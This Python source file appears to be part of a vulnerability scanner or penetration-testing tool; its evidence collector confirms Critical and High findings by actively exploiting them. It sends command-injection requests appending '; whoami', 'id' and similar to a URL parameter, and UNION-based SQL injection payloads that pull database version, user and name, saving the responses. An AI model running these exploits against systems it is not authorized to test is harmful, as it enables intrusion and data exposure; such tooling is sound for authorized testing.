# src/evidence.py
import requests
import os
import json
import base64
from datetime import datetime
from urllib.parse import urljoin

class EvidenceCollector:
    def __init__(self):
        self.evidence_dir = "evidence"
        os.makedirs(self.evidence_dir, exist_ok=True)
        
    def collect(self, vulnerability):
        """Collect evidence for a vulnerability"""
        evidence = {
            'vulnerability': vulnerability,
            'timestamp': datetime.now().isoformat(),
            'screenshots': [],
            'commands': [],
            'responses': []
        }
        
        # Take screenshot if URL is available
        if 'url' in vulnerability:
            screenshot_path = self.take_screenshot(vulnerability['url'])
            if screenshot_path:
                evidence['screenshots'].append(screenshot_path)
        
        # Collect command output if it's an exploitable vulnerability
        if vulnerability['severity'] in ['Critical', 'High']:
            command_evidence = self.collect_command_evidence(vulnerability)
            evidence['commands'].extend(command_evidence)
        
        # Save evidence to file
        self.save_evidence(evidence)
        
        return evidence
    
    def take_screenshot(self, url):
        """Take a screenshot of a URL (simulated - in real scenario use selenium)"""
        try:
            # This is a simplified version - in real scenario you'd use:
            # selenium, playwright, or a screenshot API
            
            # For now, we'll save the HTML content
            response = requests.get(url, timeout=10)
            filename = f"evidence_{datetime.now().strftime('%Y%m%d_%H%M%S')}.html"
            filepath = os.path.join(self.evidence_dir, filename)
            
            with open(filepath, 'w', encoding='utf-8') as f:
                f.write(f"<!-- Evidence for: {url} -->\n")
                f.write(f"<!-- Collected: {datetime.now()} -->\n")
                f.write(response.text)
            
            print(f"[Evidence] Saved HTML evidence: {filepath}")
            return filepath
            
        except Exception as e:
            print(f"[-] Failed to collect screenshot: {e}")
            return None
    
    def collect_command_evidence(self, vulnerability):
        """Collect evidence by executing verification commands"""
        commands = []
        
        vuln_type = vulnerability['type'].lower()
        
        if 'command injection' in vuln_type and 'url' in vulnerability:
            # Test basic command execution
            test_commands = [
                'whoami',
                'id',
                'uname -a',
                'pwd'
            ]
            
            for cmd in test_commands:
                result = self.execute_via_command_injection(vulnerability['url'], cmd)
                if result and 'error' not in result.lower():
                    commands.append({
                        'command': cmd,
                        'output': result[:500] + '...' if len(result) > 500 else result,
                        'timestamp': datetime.now().isoformat()
                    })
        
        elif 'sql injection' in vuln_type and 'url' in vulnerability:
            # Test SQLi data extraction
            test_payloads = [
                "' UNION SELECT version(),2,3--",
                "' UNION SELECT user(),2,3--",
                "' UNION SELECT database(),2,3--"
            ]
            
            for payload in test_payloads:
                result = self.execute_via_sqli(vulnerability['url'], payload)
                if result and len(result) > 100:  # Significant response
                    commands.append({
                        'command': f'SQLi: {payload}',
                        'output': result[:500] + '...' if len(result) > 500 else result,
                        'timestamp': datetime.now().isoformat()
                    })
        
        return commands
    
    def execute_via_command_injection(self, url, command):
        """Execute command via command injection vulnerability"""
        try:
            # Extract parameter from URL
            if '?' in url:
                base_url = url.split('?')[0]
                params = url.split('?')[1]
                
                # Find the parameter that's vulnerable
                for param in params.split('&'):
                    if '127.0.0.1' in param or 'localhost' in param:
                        param_name = param.split('=')[0]
                        exploit_url = f"{base_url}?{param_name}=127.0.0.1; {command}"
                        
                        response = requests.get(exploit_url, timeout=10)
                        return response.text
                        
        except Exception as e:
            return f"Error: {e}"
        
        return None
    
    def execute_via_sqli(self, url, payload):
        """Execute SQLi payload"""
        try:
            if '?' in url:
                base_url = url.split('?')[0]
                params = url.split('?')[1]
                
                # Replace the parameter value with our payload
                new_params = []
                for param in params.split('&'):
                    if '=' in param:
                        param_name, param_value = param.split('=', 1)
                        # Use payload on the first parameter we find
                        new_params.append(f"{param_name}={payload}")
                        break
                    else:
                        new_params.append(param)
                
                exploit_url = f"{base_url}?{'&'.join(new_params)}"
                response = requests.get(exploit_url, timeout=10)
                return response.text
                
        except Exception as e:
            return f"Error: {e}"
        
        return None
    
    def save_evidence(self, evidence):
        """Save evidence to JSON file"""
        try:
            filename = f"evidence_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
            filepath = os.path.join(self.evidence_dir, filename)
            
            with open(filepath, 'w', encoding='utf-8') as f:
                json.dump(evidence, f, indent=2, ensure_ascii=False)
            
            print(f"[Evidence] Saved evidence to: {filepath}")
            return filepath
            
        except Exception as e:
            print(f"[-] Failed to save evidence: {e}")
            return None
    
    def generate_evidence_summary(self):
        """Generate a summary of all collected evidence"""
        evidence_files = []
        
        for file in os.listdir(self.evidence_dir):
            if file.endswith('.json'):
                evidence_files.append(file)
        
        summary = {
            'total_evidence_files': len(evidence_files),
            'evidence_files': evidence_files,
            'generated_at': datetime.now().isoformat()
        }
        
        return summary

if __name__ == "__main__":
    collector = EvidenceCollector()
    test_vuln = {
        'type': 'Command Injection',
        'severity': 'Critical',
        'url': 'http://test.com?ip=127.0.0.1',
        'description': 'Test vulnerability'
    }
    evidence = collector.collect(test_vuln)
    print("Evidence collected:", evidence)